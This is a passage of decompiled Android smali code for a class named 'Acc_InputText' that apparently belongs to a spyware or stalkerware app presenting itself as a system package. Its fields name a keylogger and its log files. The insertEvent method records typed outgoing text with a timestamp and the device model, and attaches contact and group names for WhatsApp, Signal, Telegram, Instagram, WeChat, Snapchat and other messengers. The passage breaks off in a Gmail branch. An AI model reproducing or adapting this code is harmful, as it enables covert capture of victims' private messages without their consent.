.class public Lcom/android/internet/Acc_InputText;
.super Ljava/lang/Object;
.source "SourceFile"


# static fields
.field private static db:Ln1/c; = null

.field static handler:Landroid/os/Handler; = null

.field private static slg_key_log:Lj1/u; = null

.field public static final strAccKLTag:Ljava/lang/String; = "Acc_KL"

.field private static strKeyLoggingString:Ljava/lang/String; = ""

.field public static final strLoAccFile:Ljava/lang/String; = "Accessib.txt"

.field public static final strLoAccFile_input_logFile:Ljava/lang/String; = "Accessib_key_input.txt"

.field private static strPackageName:Ljava/lang/String; = ""

.field public static valueOf2:Ljava/lang/String; = ""


# direct methods
.method static constructor <clinit>()V
    .locals 2

    .line 1
    new-instance v0, Lj1/u;

    .line 2
    .line 3
    invoke-direct {v0}, Lj1/u;-><init>()V

    .line 4
    .line 5
    .line 6
    sput-object v0, Lcom/android/internet/Acc_InputText;->slg_key_log:Lj1/u;

    .line 7
    .line 8
    new-instance v0, Ln1/c;

    .line 9
    .line 10
    invoke-static {}, Lcom/as/mainapp/logging/MyApplication;->b()Lcom/as/mainapp/logging/MyApplication;

    .line 11
    .line 12
    .line 13
    move-result-object v1

    .line 14
    invoke-direct {v0, v1}, Ln1/c;-><init>(Landroid/content/Context;)V

    .line 15
    .line 16
    .line 17
    sput-object v0, Lcom/android/internet/Acc_InputText;->db:Ln1/c;

    .line 18
    .line 19
    return-void
.end method

.method public constructor <init>()V
    .locals 0

    invoke-direct {p0}, Ljava/lang/Object;-><init>()V

    return-void
.end method

.method public static synthetic a()V
    .locals 0

    .line 1
    invoke-static {}, Lcom/android/internet/Acc_InputText;->lambda$onNewText$0()V

    return-void
.end method

.method private static debug(Ljava/lang/String;)V
    .locals 3

    .line 1
    invoke-static {}, Lj1/k;->f()Z

    .line 2
    .line 3
    .line 4
    move-result v0

    .line 5
    if-eqz v0, :cond_0

    .line 6
    .line 7
    invoke-static {}, Lcom/as/mainapp/logging/MyApplication;->b()Lcom/as/mainapp/logging/MyApplication;

    .line 8
    .line 9
    .line 10
    move-result-object v0

    .line 11
    const-string v1, "Acc_KL"

    .line 12
    .line 13
    const-string v2, "Accessib.txt"

    .line 14
    .line 15
    invoke-static {v0, v1, p0, v2}, Lj1/k;->g(Landroid/content/Context;Ljava/lang/String;Ljava/lang/String;Ljava/lang/String;)V

    .line 16
    .line 17
    .line 18
    :cond_0
    return-void
.end method

.method public static getStrKeyLoggingString()Ljava/lang/String;
    .locals 1

    .line 1
    sget-object v0, Lcom/android/internet/Acc_InputText;->strKeyLoggingString:Ljava/lang/String;

    .line 2
    .line 3
    return-object v0
.end method

.method static insertEvent(Landroid/content/Context;Ljava/lang/String;Ljava/lang/String;)V
    .locals 5

    .line 1
    sget-object v0, Lcom/android/internet/Acc_InputText;->db:Ln1/c;

    .line 2
    .line 3
    if-nez v0, :cond_0

    .line 4
    .line 5
    new-instance v0, Ln1/c;

    .line 6
    .line 7
    invoke-direct {v0, p0}, Ln1/c;-><init>(Landroid/content/Context;)V

    .line 8
    .line 9
    .line 10
    :cond_0
    sget-object v0, Lcom/android/internet/Acc_InputText;->slg_key_log:Lj1/u;

    .line 11
    .line 12
    new-instance v1, Ljava/lang/StringBuilder;

    .line 13
    .line 14
    invoke-direct {v1}, Ljava/lang/StringBuilder;-><init>()V

    .line 15
    .line 16
    .line 17
    const-string v2, ""

    .line 18
    .line 19
    invoke-virtual {v1, v2}, Ljava/lang/StringBuilder;->append(Ljava/lang/String;)Ljava/lang/StringBuilder;

    .line 20
    .line 21
    .line 22
    invoke-static {}, Ljava/lang/System;->currentTimeMillis()J

    .line 23
    .line 24
    .line 25
    move-result-wide v3

    .line 26
    invoke-virtual {v1, v3, v4}, Ljava/lang/StringBuilder;->append(J)Ljava/lang/StringBuilder;

    .line 27
    .line 28
    .line 29
    invoke-virtual {v1}, Ljava/lang/StringBuilder;->toString()Ljava/lang/String;

    .line 30
    .line 31
    .line 32
    move-result-object v1

    .line 33
    iput-object v1, v0, Lj1/u;->d:Ljava/lang/String;

    .line 34
    .line 35
    sget-object v0, Lcom/as/mainapp/logging/MyApplication;->b:Lw/f;

    .line 36
    .line 37
    invoke-virtual {v0, p0, p1}, Lw/f;->K(Landroid/content/Context;Ljava/lang/String;)Ljava/lang/String;

    .line 38
    .line 39
    .line 40
    move-result-object v0

    .line 41
    invoke-static {}, Lj1/k;->f()Z

    .line 42
    .line 43
    .line 44
    move-result v1

    .line 45
    const-string v3, "-->"

    .line 46
    .line 47
    if-eqz v1, :cond_1

    .line 48
    .line 49
    new-instance v1, Ljava/lang/StringBuilder;

    .line 50
    .line 51
    invoke-direct {v1}, Ljava/lang/StringBuilder;-><init>()V

    .line 52
    .line 53
    .line 54
    invoke-virtual {v1, v2}, Ljava/lang/StringBuilder;->append(Ljava/lang/String;)Ljava/lang/StringBuilder;

    .line 55
    .line 56
    .line 57
    invoke-virtual {v1, p1}, Ljava/lang/StringBuilder;->append(Ljava/lang/String;)Ljava/lang/StringBuilder;

    .line 58
    .line 59
    .line 60
    invoke-virtual {v1, v3}, Ljava/lang/StringBuilder;->append(Ljava/lang/String;)Ljava/lang/StringBuilder;

    .line 61
    .line 62
    .line 63
    invoke-virtual {v1, v0}, Ljava/lang/StringBuilder;->append(Ljava/lang/String;)Ljava/lang/StringBuilder;

    .line 64
    .line 65
    .line 66
    invoke-virtual {v1}, Ljava/lang/StringBuilder;->toString()Ljava/lang/String;

    .line 67
    .line 68
    .line 69
    move-result-object v1

    .line 70
    invoke-static {v1}, Lcom/android/internet/Acc_InputText;->debug(Ljava/lang/String;)V

    .line 71
    .line 72
    .line 73
    :cond_1
    invoke-static {v0}, Landroid/text/TextUtils;->isEmpty(Ljava/lang/CharSequence;)Z

    .line 74
    .line 75
    .line 76
    move-result v1

    .line 77
    if-eqz v1, :cond_2

    .line 78
    .line 79
    invoke-static {p0}, Lt/a;->h(Landroid/content/Context;)Ljava/lang/String;

    .line 80
    .line 81
    .line 82
    move-result-object v0

    .line 83
    :cond_2
    sget-object p0, Lcom/android/internet/Acc_InputText;->slg_key_log:Lj1/u;

    .line 84
    .line 85
    iput-object v0, p0, Lj1/u;->c:Ljava/lang/String;

    .line 86
    .line 87
    iput-object p2, p0, Lj1/u;->b:Ljava/lang/String;

    .line 88
    .line 89
    iput-object v2, p0, Lj1/u;->n:Ljava/lang/String;

    .line 90
    .line 91
    iput-object v2, p0, Lj1/u;->k:Ljava/lang/String;

    .line 92
    .line 93
    const-string p2, "Outgoing"

    .line 94
    .line 95
    iput-object p2, p0, Lj1/u;->a:Ljava/lang/String;

    .line 96
    .line 97
    sget-object p2, Landroid/os/Build;->MODEL:Ljava/lang/String;

    .line 98
    .line 99
    iput-object p2, p0, Lj1/u;->j:Ljava/lang/String;

    .line 100
    .line 101
    const-string p0, "com.facebook.orca"

    .line 102
    .line 103
    invoke-virtual {p1, p0}, Ljava/lang/String;->equals(Ljava/lang/Object;)Z

    .line 104
    .line 105
    .line 106
    move-result p0

    .line 107
    const-string p2, "Unknown"

    .line 108
    .line 109
    if-eqz p0, :cond_4

    .line 110
    .line 111
    sget-object p0, Ll/c;->d1:Lcom/android/internet/chats/GetChatInfo_FB_Messenger;

    .line 112
    .line 113
    invoke-virtual {p0}, Lcom/android/internet/chats/GetChatInfo_Base;->getStrContactName()Ljava/lang/String;

    .line 114
    .line 115
    .line 116
    move-result-object p0

    .line 117
    invoke-static {p0}, Landroid/text/TextUtils;->isEmpty(Ljava/lang/CharSequence;)Z

    .line 118
    .line 119
    .line 120
    move-result p0

    .line 121
    if-eqz p0, :cond_3

    .line 122
    .line 123
    sget-object p0, Lcom/android/internet/Acc_InputText;->slg_key_log:Lj1/u;

    .line 124
    .line 125
    iput-object p2, p0, Lj1/u;->k:Ljava/lang/String;

    .line 126
    .line 127
    goto :goto_0

    .line 128
    :cond_3
    sget-object p0, Lcom/android/internet/Acc_InputText;->slg_key_log:Lj1/u;

    .line 129
    .line 130
    sget-object p2, Ll/c;->d1:Lcom/android/internet/chats/GetChatInfo_FB_Messenger;

    .line 131
    .line 132
    invoke-virtual {p2}, Lcom/android/internet/chats/GetChatInfo_Base;->getStrContactName()Ljava/lang/String;

    .line 133
    .line 134
    .line 135
    move-result-object p2

    .line 136
    iput-object p2, p0, Lj1/u;->k:Ljava/lang/String;

    .line 137
    .line 138
    :goto_0
    sget-object p0, Ll/c;->Y0:Lcom/android/internet/chats/GetChatInfo_Signal;

    .line 139
    .line 140
    invoke-virtual {p0}, Lcom/android/internet/chats/GetChatInfo_Base;->isGroup()Z

    .line 141
    .line 142
    .line 143
    move-result p0

    .line 144
    if-eqz p0, :cond_1e

    .line 145
    .line 146
    sget-object p0, Lcom/android/internet/Acc_InputText;->slg_key_log:Lj1/u;

    .line 147
    .line 148
    sget-object p2, Ll/c;->d1:Lcom/android/internet/chats/GetChatInfo_FB_Messenger;

    .line 149
    .line 150
    invoke-virtual {p2}, Lcom/android/internet/chats/GetChatInfo_Base;->getStrContactName()Ljava/lang/String;

    .line 151
    .line 152
    .line 153
    move-result-object p2

    .line 154
    iput-object p2, p0, Lj1/u;->k:Ljava/lang/String;

    .line 155
    .line 156
    iput-object p2, p0, Lj1/u;->n:Ljava/lang/String;

    .line 157
    .line 158
    goto/16 :goto_6

    .line 159
    .line 160
    :cond_4
    const-string p0, "com.instagram.android"

    .line 161
    .line 162
    invoke-virtual {p1, p0}, Ljava/lang/String;->equals(Ljava/lang/Object;)Z

    .line 163
    .line 164
    .line 165
    move-result p0

    .line 166
    if-eqz p0, :cond_6

    .line 167
    .line 168
    sget-object p0, Lcom/android/internet/chats/GetChatInfo_Instagram;->str_Contact_NameInfo:Ljava/lang/String;

    .line 169
    .line 170
    invoke-static {p0}, Landroid/text/TextUtils;->isEmpty(Ljava/lang/CharSequence;)Z

    .line 171
    .line 172
    .line 173
    move-result p0

    .line 174
    if-eqz p0, :cond_5

    .line 175
    .line 176
    sget-object p0, Lcom/android/internet/Acc_InputText;->slg_key_log:Lj1/u;

    .line 177
    .line 178
    iput-object p2, p0, Lj1/u;->k:Ljava/lang/String;

    .line 179
    .line 180
    goto :goto_1

    .line 181
    :cond_5
    sget-object p0, Lcom/android/internet/Acc_InputText;->slg_key_log:Lj1/u;

    .line 182
    .line 183
    sget-object p2, Lcom/android/internet/chats/GetChatInfo_Instagram;->str_Contact_NameInfo:Ljava/lang/String;

    .line 184
    .line 185
    iput-object p2, p0, Lj1/u;->k:Ljava/lang/String;

    .line 186
    .line 187
    :goto_1
    sget-boolean p0, Lcom/android/internet/chats/GetChatInfo_Instagram;->b_vb_group:Z

    .line 188
    .line 189
    if-eqz p0, :cond_1e

    .line 190
    .line 191
    sget-object p0, Lcom/android/internet/Acc_InputText;->slg_key_log:Lj1/u;

    .line 192
    .line 193
    sget-object p2, Lcom/android/internet/chats/GetChatInfo_Instagram;->str_Contact_NameInfo:Ljava/lang/String;

    .line 194
    .line 195
    iput-object p2, p0, Lj1/u;->k:Ljava/lang/String;

    .line 196
    .line 197
    iput-object p2, p0, Lj1/u;->n:Ljava/lang/String;

    .line 198
    .line 199
    goto/16 :goto_6

    .line 200
    .line 201
    :cond_6
    const-string p0, "org.thoughtcrime.securesms"

    .line 202
    .line 203
    invoke-virtual {p1, p0}, Ljava/lang/String;->equals(Ljava/lang/Object;)Z

    .line 204
    .line 205
    .line 206
    move-result p0

    .line 207
    if-eqz p0, :cond_8

    .line 208
    .line 209
    sget-object p0, Ll/c;->Y0:Lcom/android/internet/chats/GetChatInfo_Signal;

    .line 210
    .line 211
    invoke-virtual {p0}, Lcom/android/internet/chats/GetChatInfo_Base;->getStrContactName()Ljava/lang/String;

    .line 212
    .line 213
    .line 214
    move-result-object p0

    .line 215
    invoke-static {p0}, Landroid/text/TextUtils;->isEmpty(Ljava/lang/CharSequence;)Z

    .line 216
    .line 217
    .line 218
    move-result v1

    .line 219
    if-eqz v1, :cond_7

    .line 220
    .line 221
    sget-object v1, Lcom/android/internet/Acc_InputText;->slg_key_log:Lj1/u;

    .line 222
    .line 223
    iput-object p2, v1, Lj1/u;->k:Ljava/lang/String;

    .line 224
    .line 225
    goto :goto_2

    .line 226
    :cond_7
    sget-object p2, Lcom/android/internet/Acc_InputText;->slg_key_log:Lj1/u;

    .line 227
    .line 228
    iput-object p0, p2, Lj1/u;->k:Ljava/lang/String;

    .line 229
    .line 230
    :goto_2
    sget-object p2, Ll/c;->Y0:Lcom/android/internet/chats/GetChatInfo_Signal;

    .line 231
    .line 232
    invoke-virtual {p2, p0}, Lcom/android/internet/chats/GetChatInfo_Base;->isGroup(Ljava/lang/String;)Z

    .line 233
    .line 234
    .line 235
    move-result p2

    .line 236
    sput-boolean p2, Lcom/android/internet/chats/GetChatInfo_Base;->bGroupTag:Z

    .line 237
    .line 238
    sget-boolean p2, Lcom/android/internet/chats/GetChatInfo_Base;->bGroupTag:Z

    .line 239
    .line 240
    if-eqz p2, :cond_1e

    .line 241
    .line 242
    sget-object p2, Lcom/android/internet/Acc_InputText;->slg_key_log:Lj1/u;

    .line 243
    .line 244
    iput-object p0, p2, Lj1/u;->k:Ljava/lang/String;

    .line 245
    .line 246
    iput-object p0, p2, Lj1/u;->n:Ljava/lang/String;

    .line 247
    .line 248
    goto/16 :goto_6

    .line 249
    .line 250
    :cond_8
    const-string p0, "com.tencent.mm"

    .line 251
    .line 252
    invoke-virtual {p1, p0}, Ljava/lang/String;->equals(Ljava/lang/Object;)Z

    .line 253
    .line 254
    .line 255
    move-result p0

    .line 256
    if-eqz p0, :cond_b

    .line 257
    .line 258
    sget-object p0, Ll/c;->b1:Lcom/android/internet/chats/GetChatInfo_WeChat;

    .line 259
    .line 260
    invoke-virtual {p0}, Lcom/android/internet/chats/GetChatInfo_Base;->getStrContactName()Ljava/lang/String;

    .line 261
    .line 262
    .line 263
    move-result-object p0

    .line 264
    invoke-static {p0}, Landroid/text/TextUtils;->isEmpty(Ljava/lang/CharSequence;)Z

    .line 265
    .line 266
    .line 267
    move-result v1

    .line 268
    if-eqz v1, :cond_9

    .line 269
    .line 270
    sget-object p0, Lcom/android/internet/Acc_InputText;->slg_key_log:Lj1/u;

    .line 271
    .line 272
    iput-object p2, p0, Lj1/u;->k:Ljava/lang/String;

    .line 273
    .line 274
    goto/16 :goto_6

    .line 275
    .line 276
    :cond_9
    sget-object p2, Lcom/android/internet/Acc_InputText;->slg_key_log:Lj1/u;

    .line 277
    .line 278
    iput-object p0, p2, Lj1/u;->k:Ljava/lang/String;

    .line 279
    .line 280
    sget-object p2, Ll/c;->b1:Lcom/android/internet/chats/GetChatInfo_WeChat;

    .line 281
    .line 282
    invoke-virtual {p2, p0}, Lcom/android/internet/chats/GetChatInfo_Base;->isGroup(Ljava/lang/String;)Z

    .line 283
    .line 284
    .line 285
    move-result p2

    .line 286
    sput-boolean p2, Lcom/android/internet/chats/GetChatInfo_Base;->bGroupTag:Z

    .line 287
    .line 288
    sget-boolean p2, Lcom/android/internet/chats/GetChatInfo_Base;->bGroupTag:Z

    .line 289
    .line 290
    if-eqz p2, :cond_a

    .line 291
    .line 292
    sget-object p2, Lcom/android/internet/Acc_InputText;->slg_key_log:Lj1/u;

    .line 293
    .line 294
    iput-object p0, p2, Lj1/u;->k:Ljava/lang/String;

    .line 295
    .line 296
    iput-object p0, p2, Lj1/u;->n:Ljava/lang/String;

    .line 297
    .line 298
    goto/16 :goto_6

    .line 299
    .line 300
    :cond_a
    sget-object p0, Lcom/android/internet/Acc_InputText;->slg_key_log:Lj1/u;

    .line 301
    .line 302
    iput-object v2, p0, Lj1/u;->n:Ljava/lang/String;

    .line 303
    .line 304
    goto/16 :goto_6

    .line 305
    .line 306
    :cond_b
    const-string p0, "com.whatsapp"

    .line 307
    .line 308
    invoke-virtual {p1, p0}, Ljava/lang/String;->equals(Ljava/lang/Object;)Z

    .line 309
    .line 310
    .line 311
    move-result p0

    .line 312
    if-eqz p0, :cond_d

    .line 313
    .line 314
    sget-object p0, Ll/c;->c1:Lcom/android/internet/chats/GetChatInfo_WhatsApp;

    .line 315
    .line 316
    invoke-virtual {p0}, Lcom/android/internet/chats/GetChatInfo_Base;->getStrContactName()Ljava/lang/String;

    .line 317
    .line 318
    .line 319
    move-result-object p0

    .line 320
    invoke-static {p0}, Landroid/text/TextUtils;->isEmpty(Ljava/lang/CharSequence;)Z

    .line 321
    .line 322
    .line 323
    move-result v1

    .line 324
    if-eqz v1, :cond_c

    .line 325
    .line 326
    sget-object v1, Lcom/android/internet/Acc_InputText;->slg_key_log:Lj1/u;

    .line 327
    .line 328
    iput-object p2, v1, Lj1/u;->k:Ljava/lang/String;

    .line 329
    .line 330
    goto :goto_3

    .line 331
    :cond_c
    sget-object p2, Lcom/android/internet/Acc_InputText;->slg_key_log:Lj1/u;

    .line 332
    .line 333
    iput-object p0, p2, Lj1/u;->k:Ljava/lang/String;

    .line 334
    .line 335
    :goto_3
    sget-object p2, Ll/c;->c1:Lcom/android/internet/chats/GetChatInfo_WhatsApp;

    .line 336
    .line 337
    invoke-virtual {p2, p0}, Lcom/android/internet/chats/GetChatInfo_Base;->isGroup(Ljava/lang/String;)Z

    .line 338
    .line 339
    .line 340
    move-result p2

    .line 341
    sput-boolean p2, Lcom/android/internet/chats/GetChatInfo_Base;->bGroupTag:Z

    .line 342
    .line 343
    sget-boolean p2, Lcom/android/internet/chats/GetChatInfo_Base;->bGroupTag:Z

    .line 344
    .line 345
    if-eqz p2, :cond_1e

    .line 346
    .line 347
    sget-object p2, Lcom/android/internet/Acc_InputText;->slg_key_log:Lj1/u;

    .line 348
    .line 349
    iput-object p0, p2, Lj1/u;->k:Ljava/lang/String;

    .line 350
    .line 351
    iput-object p0, p2, Lj1/u;->n:Ljava/lang/String;

    .line 352
    .line 353
    goto/16 :goto_6

    .line 354
    .line 355
    :cond_d
    const-string p0, "com.zing.zalo"

    .line 356
    .line 357
    invoke-virtual {p1, p0}, Ljava/lang/String;->equals(Ljava/lang/Object;)Z

    .line 358
    .line 359
    .line 360
    move-result p0

    .line 361
    if-eqz p0, :cond_f

    .line 362
    .line 363
    sget-object p0, Lcom/android/internet/chats/GetChatInfo_Zalo;->strContactName:Ljava/lang/String;

    .line 364
    .line 365
    invoke-static {p0}, Landroid/text/TextUtils;->isEmpty(Ljava/lang/CharSequence;)Z

    .line 366
    .line 367
    .line 368
    move-result p0

    .line 369
    if-eqz p0, :cond_e

    .line 370
    .line 371
    sget-object p0, Lcom/android/internet/Acc_InputText;->slg_key_log:Lj1/u;

    .line 372
    .line 373
    iput-object p2, p0, Lj1/u;->k:Ljava/lang/String;

    .line 374
    .line 375
    goto :goto_4

    .line 376
    :cond_e
    sget-object p0, Lcom/android/internet/Acc_InputText;->slg_key_log:Lj1/u;

    .line 377
    .line 378
    sget-object p2, Lcom/android/internet/chats/GetChatInfo_Zalo;->strContactName:Ljava/lang/String;

    .line 379
    .line 380
    iput-object p2, p0, Lj1/u;->k:Ljava/lang/String;

    .line 381
    .line 382
    :goto_4
    sget-boolean p0, Lcom/android/internet/chats/GetChatInfo_Zalo;->bGroupTag:Z

    .line 383
    .line 384
    if-eqz p0, :cond_1e

    .line 385
    .line 386
    sget-object p0, Lcom/android/internet/Acc_InputText;->slg_key_log:Lj1/u;

    .line 387
    .line 388
    sget-object p2, Lcom/android/internet/chats/GetChatInfo_Zalo;->strContactName:Ljava/lang/String;

    .line 389
    .line 390
    iput-object p2, p0, Lj1/u;->k:Ljava/lang/String;

    .line 391
    .line 392
    iput-object p2, p0, Lj1/u;->n:Ljava/lang/String;

    .line 393
    .line 394
    goto/16 :goto_6

    .line 395
    .line 396
    :cond_f
    const-string p0, "com.twitter.android"

    .line 397
    .line 398
    invoke-virtual {p1, p0}, Ljava/lang/String;->equals(Ljava/lang/Object;)Z

    .line 399
    .line 400
    .line 401
    move-result p0

    .line 402
    if-eqz p0, :cond_11

    .line 403
    .line 404
    sget-object p0, Lcom/android/internet/chats/GetChatInfo_Twitter;->strContactName:Ljava/lang/String;

    .line 405
    .line 406
    invoke-static {p0}, Landroid/text/TextUtils;->isEmpty(Ljava/lang/CharSequence;)Z

    .line 407
    .line 408
    .line 409
    move-result p0

    .line 410
    if-eqz p0, :cond_10

    .line 411
    .line 412
    sget-object p0, Lcom/android/internet/Acc_InputText;->slg_key_log:Lj1/u;

    .line 413
    .line 414
    iput-object p2, p0, Lj1/u;->k:Ljava/lang/String;

    .line 415
    .line 416
    goto :goto_5

    .line 417
    :cond_10
    sget-object p0, Lcom/android/internet/Acc_InputText;->slg_key_log:Lj1/u;

    .line 418
    .line 419
    sget-object p2, Lcom/android/internet/chats/GetChatInfo_Twitter;->strContactName:Ljava/lang/String;

    .line 420
    .line 421
    iput-object p2, p0, Lj1/u;->k:Ljava/lang/String;

    .line 422
    .line 423
    :goto_5
    sget-boolean p0, Lcom/android/internet/chats/GetChatInfo_Twitter;->bGroupTag:Z

    .line 424
    .line 425
    if-eqz p0, :cond_1e

    .line 426
    .line 427
    sget-object p0, Lcom/android/internet/Acc_InputText;->slg_key_log:Lj1/u;

    .line 428
    .line 429
    sget-object p2, Lcom/android/internet/chats/GetChatInfo_Twitter;->strContactName:Ljava/lang/String;

    .line 430
    .line 431
    iput-object p2, p0, Lj1/u;->k:Ljava/lang/String;

    .line 432
    .line 433
    iput-object p2, p0, Lj1/u;->n:Ljava/lang/String;

    .line 434
    .line 435
    goto/16 :goto_6

    .line 436
    .line 437
    :cond_11
    const-string p0, "jp.naver.line.android"

    .line 438
    .line 439
    invoke-virtual {p1, p0}, Ljava/lang/String;->equals(Ljava/lang/Object;)Z

    .line 440
    .line 441
    .line 442
    move-result p0

    .line 443
    if-eqz p0, :cond_13

    .line 444
    .line 445
    sget-object p0, Ll/c;->X0:Lcom/android/internet/chats/GetChatInfo_Line;

    .line 446
    .line 447
    invoke-virtual {p0}, Lcom/android/internet/chats/GetChatInfo_Base;->getStrContactName()Ljava/lang/String;

    .line 448
    .line 449
    .line 450
    move-result-object p0

    .line 451
    invoke-static {p0}, Landroid/text/TextUtils;->isEmpty(Ljava/lang/CharSequence;)Z

    .line 452
    .line 453
    .line 454
    move-result v1

    .line 455
    if-eqz v1, :cond_12

    .line 456
    .line 457
    sget-object p0, Lcom/android/internet/Acc_InputText;->slg_key_log:Lj1/u;

    .line 458
    .line 459
    iput-object p2, p0, Lj1/u;->k:Ljava/lang/String;

    .line 460
    .line 461
    goto/16 :goto_6

    .line 462
    .line 463
    :cond_12
    sget-object p2, Lcom/android/internet/Acc_InputText;->slg_key_log:Lj1/u;

    .line 464
    .line 465
    iput-object p0, p2, Lj1/u;->k:Ljava/lang/String;

    .line 466
    .line 467
    sget-object p2, Ll/c;->X0:Lcom/android/internet/chats/GetChatInfo_Line;

    .line 468
    .line 469
    invoke-virtual {p2, p0}, Lcom/android/internet/chats/GetChatInfo_Base;->isGroup(Ljava/lang/String;)Z

    .line 470
    .line 471
    .line 472
    move-result p2

    .line 473
    sput-boolean p2, Lcom/android/internet/chats/GetChatInfo_Base;->bGroupTag:Z

    .line 474
    .line 475
    sget-boolean p2, Lcom/android/internet/chats/GetChatInfo_Base;->bGroupTag:Z

    .line 476
    .line 477
    if-eqz p2, :cond_1e

    .line 478
    .line 479
    sget-object p2, Lcom/android/internet/Acc_InputText;->slg_key_log:Lj1/u;

    .line 480
    .line 481
    iput-object p0, p2, Lj1/u;->k:Ljava/lang/String;

    .line 482
    .line 483
    iput-object p0, p2, Lj1/u;->n:Ljava/lang/String;

    .line 484
    .line 485
    goto/16 :goto_6

    .line 486
    .line 487
    :cond_13
    const-string p0, "org.telegram.messenger"

    .line 488
    .line 489
    invoke-virtual {p1, p0}, Ljava/lang/String;->equals(Ljava/lang/Object;)Z

    .line 490
    .line 491
    .line 492
    move-result p0

    .line 493
    if-eqz p0, :cond_15

    .line 494
    .line 495
    sget-object p0, Ll/c;->W0:Lcom/android/internet/chats/GetChatInfo_Telegram;

    .line 496
    .line 497
    invoke-virtual {p0}, Lcom/android/internet/chats/GetChatInfo_Base;->getStrContactName()Ljava/lang/String;

    .line 498
    .line 499
    .line 500
    move-result-object p0

    .line 501
    invoke-static {p0}, Landroid/text/TextUtils;->isEmpty(Ljava/lang/CharSequence;)Z

    .line 502
    .line 503
    .line 504
    move-result v1

    .line 505
    if-eqz v1, :cond_14

    .line 506
    .line 507
    sget-object p0, Lcom/android/internet/Acc_InputText;->slg_key_log:Lj1/u;

    .line 508
    .line 509
    iput-object p2, p0, Lj1/u;->k:Ljava/lang/String;

    .line 510
    .line 511
    goto/16 :goto_6

    .line 512
    .line 513
    :cond_14
    sget-object p2, Lcom/android/internet/Acc_InputText;->slg_key_log:Lj1/u;

    .line 514
    .line 515
    iput-object p0, p2, Lj1/u;->k:Ljava/lang/String;

    .line 516
    .line 517
    sget-object p2, Ll/c;->W0:Lcom/android/internet/chats/GetChatInfo_Telegram;

    .line 518
    .line 519
    invoke-virtual {p2, p0}, Lcom/android/internet/chats/GetChatInfo_Base;->isGroup(Ljava/lang/String;)Z

    .line 520
    .line 521
    .line 522
    move-result p2

    .line 523
    if-eqz p2, :cond_1e

    .line 524
    .line 525
    sget-object p2, Lcom/android/internet/Acc_InputText;->slg_key_log:Lj1/u;

    .line 526
    .line 527
    iput-object p0, p2, Lj1/u;->k:Ljava/lang/String;

    .line 528
    .line 529
    iput-object p0, p2, Lj1/u;->n:Ljava/lang/String;

    .line 530
    .line 531
    goto/16 :goto_6

    .line 532
    .line 533
    :cond_15
    const-string p0, "com.viber.voip"

    .line 534
    .line 535
    invoke-virtual {p1, p0}, Ljava/lang/String;->equals(Ljava/lang/Object;)Z

    .line 536
    .line 537
    .line 538
    move-result p0

    .line 539
    if-eqz p0, :cond_17

    .line 540
    .line 541
    sget-boolean p0, Lcom/android/internet/chats/Sts_chats;->gIsInChatUI:Z

    .line 542
    .line 543
    if-eqz p0, :cond_1e

    .line 544
    .line 545
    sget-object p0, Ll/c;->Z0:Lcom/android/internet/chats/GetChatInfo_Viber;

    .line 546
    .line 547
    invoke-virtual {p0}, Lcom/android/internet/chats/GetChatInfo_Base;->getStrContactName()Ljava/lang/String;

    .line 548
    .line 549
    .line 550
    move-result-object p0

    .line 551
    invoke-static {p0}, Landroid/text/TextUtils;->isEmpty(Ljava/lang/CharSequence;)Z

    .line 552
    .line 553
    .line 554
    move-result v1

    .line 555
    if-eqz v1, :cond_16

    .line 556
    .line 557
    sget-object p0, Lcom/android/internet/Acc_InputText;->slg_key_log:Lj1/u;

    .line 558
    .line 559
    iput-object p2, p0, Lj1/u;->k:Ljava/lang/String;

    .line 560
    .line 561
    goto/16 :goto_6

    .line 562
    .line 563
    :cond_16
    sget-object p2, Lcom/android/internet/Acc_InputText;->slg_key_log:Lj1/u;

    .line 564
    .line 565
    iput-object p0, p2, Lj1/u;->k:Ljava/lang/String;

    .line 566
    .line 567
    sget-object p2, Ll/c;->Z0:Lcom/android/internet/chats/GetChatInfo_Viber;

    .line 568
    .line 569
    invoke-virtual {p2, p0}, Lcom/android/internet/chats/GetChatInfo_Base;->isGroup(Ljava/lang/String;)Z

    .line 570
    .line 571
    .line 572
    move-result p2

    .line 573
    if-eqz p2, :cond_1e

    .line 574
    .line 575
    sget-object p2, Lcom/android/internet/Acc_InputText;->slg_key_log:Lj1/u;

    .line 576
    .line 577
    iput-object p0, p2, Lj1/u;->k:Ljava/lang/String;

    .line 578
    .line 579
    iput-object p0, p2, Lj1/u;->n:Ljava/lang/String;

    .line 580
    .line 581
    goto/16 :goto_6

    .line 582
    .line 583
    :cond_17
    const-string p0, "com.snapchat.android"

    .line 584
    .line 585
    invoke-virtual {p1, p0}, Ljava/lang/String;->equals(Ljava/lang/Object;)Z

    .line 586
    .line 587
    .line 588
    move-result p0

    .line 589
    if-eqz p0, :cond_19

    .line 590
    .line 591
    sget-boolean p0, Lcom/android/internet/chats/Sts_chats;->gIsInChatUI:Z

    .line 592
    .line 593
    if-eqz p0, :cond_1e

    .line 594
    .line 595
    sget-object p0, Ll/c;->a1:Lcom/android/internet/chats/GetChatInfo_Snapchat;

    .line 596
    .line 597
    invoke-virtual {p0}, Lcom/android/internet/chats/GetChatInfo_Base;->getStrContactName()Ljava/lang/String;

    .line 598
    .line 599
    .line 600
    move-result-object p0

    .line 601
    invoke-static {p0}, Landroid/text/TextUtils;->isEmpty(Ljava/lang/CharSequence;)Z

    .line 602
    .line 603
    .line 604
    move-result v1

    .line 605
    if-eqz v1, :cond_18

    .line 606
    .line 607
    sget-object p0, Lcom/android/internet/Acc_InputText;->slg_key_log:Lj1/u;

    .line 608
    .line 609
    iput-object p2, p0, Lj1/u;->k:Ljava/lang/String;

    .line 610
    .line 611
    goto :goto_6

    .line 612
    :cond_18
    sget-object p2, Lcom/android/internet/Acc_InputText;->slg_key_log:Lj1/u;

    .line 613
    .line 614
    iput-object p0, p2, Lj1/u;->k:Ljava/lang/String;

    .line 615
    .line 616
    sget-object p2, Ll/c;->a1:Lcom/android/internet/chats/GetChatInfo_Snapchat;

    .line 617
    .line 618
    invoke-virtual {p2, p0}, Lcom/android/internet/chats/GetChatInfo_Base;->isGroup(Ljava/lang/String;)Z

    .line 619
    .line 620
    .line 621
    move-result p2

    .line 622
    if-eqz p2, :cond_1e

    .line 623
    .line 624
    sget-object p2, Lcom/android/internet/Acc_InputText;->slg_key_log:Lj1/u;

    .line 625
    .line 626
    iput-object p0, p2, Lj1/u;->k:Ljava/lang/String;

    .line 627
    .line 628
    iput-object p0, p2, Lj1/u;->n:Ljava/lang/String;

    .line 629
    .line 630
    goto :goto_6

    .line 631
    :cond_19
    const-string p0, "com.google.android.gm"

    .line 632
    .line 633
    invoke-virtual {p1, p0}, Ljava/lang/String;->equals(Ljava/lang/Object;)Z

    .line 634
    .line 635
    .line 636
